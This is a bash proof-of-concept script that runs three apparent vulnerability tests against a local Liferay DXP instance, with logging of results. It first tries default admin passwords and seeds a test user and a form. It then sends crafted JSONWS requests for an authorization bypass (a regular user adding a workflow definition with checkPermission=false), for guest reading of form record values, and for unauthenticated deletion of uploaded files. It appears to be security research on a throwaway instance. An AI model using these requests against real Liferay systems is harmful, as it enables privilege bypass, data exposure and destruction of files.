#!/bin/bash
# Liferay DXP 2026.Q3 live PoC runner — B-1 / C-2 / C-1 (self-hosted throwaway instance only)
set +e
cd "$(dirname "$0")"
RES=RESULTS.md
: > "$RES"
log(){ echo "$@" | tee -a "$RES"; }
B=http://localhost:8080
ADMIN_USER='test@liferay.com'

log "# RESULTS — Liferay live PoC (Codespace run)"
log "Date: $(date -u '+%Y-%m-%d %H:%M:%S UTC')"
log ""

# ---------- Phase 0: container ----------
log "## Phase 0 — container"
docker ps -a --filter name=liferay --format '{{.Names}} {{.Status}}' | tee -a "$RES"
if ! docker ps --filter name=liferay --format '{{.Names}}' | grep -q '^liferay$'; then
  log "Container not running — starting it."
  docker start liferay 2>&1 | tee -a "$RES"
fi
for i in $(seq 1 60); do
  code=$(curl -s -o /dev/null -w '%{http_code}' $B/)
  [ "$code" = "200" ] && break
  sleep 10
done
log "Root HTTP code after wait: $code"
docker stats --no-stream --format '{{.Name}} MEM {{.MemUsage}}' liferay 2>/dev/null | tee -a "$RES"
log ""

# ---------- Phase 1: find working admin credentials / wait for JSONWS readiness ----------
log "## Phase 1 — JSONWS readiness"
ADMIN_PASS=''
for pw in test Liferay12345; do
  body=$(curl -s -u $ADMIN_USER:$pw $B/api/jsonws/user/get-current-user)
  log "get-current-user with password '$pw' -> ${body:0:200}"
  if [ "$body" != "{}" ] && [ -n "$body" ]; then ADMIN_PASS=$pw; break; fi
done
if [ -z "$ADMIN_PASS" ]; then
  # keep waiting — services may still be initialising
  for i in $(seq 1 30); do
    sleep 20
    body=$(curl -s -u $ADMIN_USER:test $B/api/jsonws/user/get-current-user)
    if [ "$body" != "{}" ] && [ -n "$body" ]; then ADMIN_PASS=test; log "JSONWS became ready after extra wait: ${body:0:200}"; break; fi
  done
fi
if [ -z "$ADMIN_PASS" ]; then
  log "VERDICT: BLOCKED — JSONWS never returned an authenticated user object (always {}). Raw last body: $body"
  git add RESULTS.md 2>/dev/null; git -c user.email=poc@local -c user.name=poc commit -q -m "RESULTS: blocked at JSONWS readiness" 2>/dev/null; git push -q origin liferay-poc 2>/dev/null
  log "PUSHED"
  exit 0
fi
A="$ADMIN_USER:$ADMIN_PASS"
log "Admin credentials working (password: $ADMIN_PASS)"
log ""

# ---------- Phase 2: seeding ----------
log "## Phase 2 — seeding"
CID=$(curl -s -u $A "$B/api/jsonws/company/get-company-by-virtual-host?virtualHost=localhost" | grep -o '"companyId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
log "COMPANY_ID=$CID"
curl -s -u $A -X POST $B/api/jsonws/user/add-user -d companyId=$CID -d autoPassword=false -d password1=Test12345 -d password2=Test12345 -d autoScreenName=false -d screenName=reguser -d emailAddress=reg@test.local -d firstName=Regular -d lastName=User -d facebookId=0 -d openId= -d locale=en_US -d middleName= -d prefixListTypeId=0 -d suffixListTypeId=0 -d male=true -d birthdayMonth=1 -d birthdayDay=1 -d birthdayYear=1990 -d jobTitle= > add-user.json
log "add-user response: $(head -c 400 add-user.json)"
REGID=$(grep -o '"userId": *[0-9]*' add-user.json | head -1 | grep -o '[0-9]*$')
if [ -z "$REGID" ]; then
  # maybe the user already exists from an earlier attempt
  REGID=$(curl -s -u $A "$B/api/jsonws/user/get-user-by-email-address?companyId=$CID&emailAddress=reg@test.local" | grep -o '"userId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
  log "add-user gave no userId; lookup by email -> REGULAR_USER_ID=$REGID"
else
  log "REGULAR_USER_ID=$REGID"
fi
REG='reg@test.local:Test12345'
regbody=$(curl -s -u $REG $B/api/jsonws/user/get-current-user)
log "Regular user get-current-user: ${regbody:0:300}"
log ""

# Form seeding via JSONWS DDM (best effort, 2 attempts)
echo "poc file content" > poc.txt
FID=''; RECID=''; FILEID=''
GROUPID=$(curl -s -u $A "$B/api/jsonws/group/get-group-by-name?companyId=$CID&name=Guest" | grep -o '"groupId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
log "GUEST_GROUP_ID=$GROUPID"
STRUCT='{"availableLanguageIds":["en_US"],"defaultLanguageId":"en_US","fields":[{"label":{"en_US":"FileUpload"},"name":"FileUpload","predefinedValue":{"en_US":""},"required":false,"showLabel":true,"type":"document-library"},{"label":{"en_US":"Notes"},"name":"Notes","predefinedValue":{"en_US":""},"required":false,"showLabel":true,"type":"text"}]}'
for attempt in 1 2; do
  SID=$(curl -s -u $A -X POST $B/api/jsonws/ddm.ddmstructure/add-structure -d userId=$REGID -d groupId=$GROUPID -d classNameId=0 -d structureKey= -d nameMap='{"en_US":"PoC Form"}' -d descriptionMap='{"en_US":"poc"}' -d definition="$STRUCT" -d storageType=json -d type=0 | grep -o '"structureId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
  log "add-structure attempt $attempt -> STRUCTURE_ID=$SID"
  [ -n "$SID" ] && break
done
if [ -n "$SID" ]; then
  FID=$(curl -s -u $A -X POST $B/api/jsonws/ddm.ddmforminstance/add-form-instance -d groupId=$GROUPID -d nameMap='{"en_US":"PoC Form"}' -d descriptionMap='{"en_US":"poc"}' -d formInstanceId=0 -d structureId=$SID | grep -o '"formInstanceId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
  log "FORM_INSTANCE_ID=$FID"
fi
if [ -n "$FID" ]; then
  VALS='{"en_US":{"FileUpload":[],"Notes":"hello"}}'
  rec=$(curl -s -u $A -X POST $B/api/jsonws/ddm.ddmforminstancerecord/add-form-instance-record -F formInstanceId=$FID -F serviceContext='{"scopeGroupId":'$GROUPID'}' -F formValues="$VALS" -F file=@poc.txt\;type=text/plain\;filename=poc.txt)
  log "add-form-instance-record response: ${rec:0:400}"
  RECID=$(echo "$rec" | grep -o '"formInstanceRecordId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
  log "RECORD_ID=$RECID"
  FILEID=$(echo "$rec" | grep -o '"fileEntryId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
  if [ -z "$FILEID" ]; then
    FILEID=$(curl -s -u $A "$B/api/jsonws/dlapp/get-file-entries?repositoryId=$GROUPID&folderId=0" | grep -o '"fileEntryId": *[0-9]*' | head -1 | grep -o '[0-9]*$')
  fi
  log "FILE_ID=$FILEID"
fi
log ""

# ---------- Phase 3: TEST B-1 ----------
log "## TEST B-1 — workflow definition authorization bypass"
docker cp poc-b1-workflow-definition.xml liferay:/tmp/poc-b1.xml 2>&1 | tee -a "$RES"
BASE="http://localhost:8080/api/jsonws/invoke"
CT='Content-Type: application/x-www-form-urlencoded'
run_b1(){ # $1 label, $2 auth, $3 checkPermission
  cmd='{"+userId": "'$REGID'", "/kaleo.kaleodefinition/add-kaleo-definition": {"name": "POCB1", "title": "POCB1", "description": "poc", "content": "FILEBYTES", "version": 1, "serviceContext": {"companyId": "'$CID'", "scopeGroupId": "'$GROUPID'", "userId": "'$REGID'", "checkPermission": '$3'}}}'
  docker exec liferay python3 -c "
import json,sys
xml=open('/tmp/poc-b1.xml').read()
cmd=json.loads(sys.argv[1])
cmd['/kaleo.kaleodefinition/add-kaleo-definition']['content']=xml
print(json.dumps({'cmd': json.dumps(cmd)}))
" "$cmd" > /tmp/b1body.txt 2>/tmp/b1err.txt
  if [ ! -s /tmp/b1body.txt ]; then log "$1: body-build FAILED: $(cat /tmp/b1err.txt | head -c 300)"; return; fi
  resp=$(curl -s -w '\nHTTP:%{http_code}' -u $2 -X POST "$BASE" -H "$CT" --data-urlencode cmd@/tmp/b1body.txt)
  log "--- $1 (checkPermission=$3)"
  log "$resp"
}
if [ -n "$REGID" ] && [ -f poc-b1-workflow-definition.xml ]; then
  run_b1 "B-1 BYPASS ATTEMPT (regular user)" "$REG" false
  run_b1 "B-1 CONTROL (regular user)" "$REG" true
  run_b1 "B-1 POSITIVE CONTROL (omni-admin)" "$A" true
else
  log "B-1 BLOCKED — REGULAR_USER_ID or XML missing (REGID=$REGID)."
fi
log ""

# ---------- Phase 4: TEST C-2 ----------
log "## TEST C-2 — form record field values exposure"
if [ -n "$FID" ]; then
  c2url="$B/api/jsonws/invoke"
  for who in "GUEST:" "REGULAR:$REG"; do
    label=${who%%:*}; auth=${who#*:}
    if [ -n "$auth" ]; then
      resp=$(curl -s -w '\nHTTP:%{http_code}' -u $auth -X POST "$c2url" -H "$CT" --data-urlencode cmd='{"/ddm.ddmforminstancerecord/get-form-records-field-values": {"formInstanceId": "'$FID'", "field": "Notes"}}')
    else
      resp=$(curl -s -w '\nHTTP:%{http_code}' -X POST "$c2url" -H "$CT" --data-urlencode cmd='{"/ddm.ddmforminstancerecord/get-form-records-field-values": {"formInstanceId": "'$FID'", "field": "Notes"}}')
    fi
    log "--- C-2 as $label"; log "$resp"
  done
else
  log "C-2 BLOCKED — no FORM_INSTANCE_ID (form seeding failed; see Phase 2 log)."
fi
log ""

# ---------- Phase 5: TEST C-1 ----------
log "## TEST C-1 — unauthenticated form file deletion"
if [ -n "$FILEID" ]; then
  before=$(curl -s -o /dev/null -w '%{http_code}' -u $A "$B/api/jsonws/dlapp/get-file-entry?fileEntryId=$FILEID")
  log "File entry as admin BEFORE guest delete: HTTP $before"
  resp=$(curl -s -w '\nHTTP:%{http_code}' -X POST "http://localhost:8080/o/dynamic-data-mapping-form-field-type/display-form-field-types/delete-form-uploaded-file?formInstanceRecordId=$RECID&fieldName=FileUpload&fileId=$FILEID")
  log "--- C-1 guest DELETE request"; log "$resp"
  after=$(curl -s -o /dev/null -w '%{http_code}' -u $A "$B/api/jsonws/dlapp/get-file-entry?fileEntryId=$FILEID")
  log "File entry as admin AFTER guest delete: HTTP $after"
else
  log "C-1 BLOCKED — no FILE_ID (form seeding/upload failed; see Phase 2 log)."
fi
log ""
log "DONE."
git add RESULTS.md 2>/dev/null
git -c user.email=poc@local -c user.name=poc commit -q -m "RESULTS: live PoC run $(date -u '+%Y-%m-%d %H:%M UTC')" 2>/dev/null
git push -q origin liferay-poc 2>/dev/null && log "RESULTS PUSHED" || log "PUSH FAILED — RESULTS.md is in this folder"
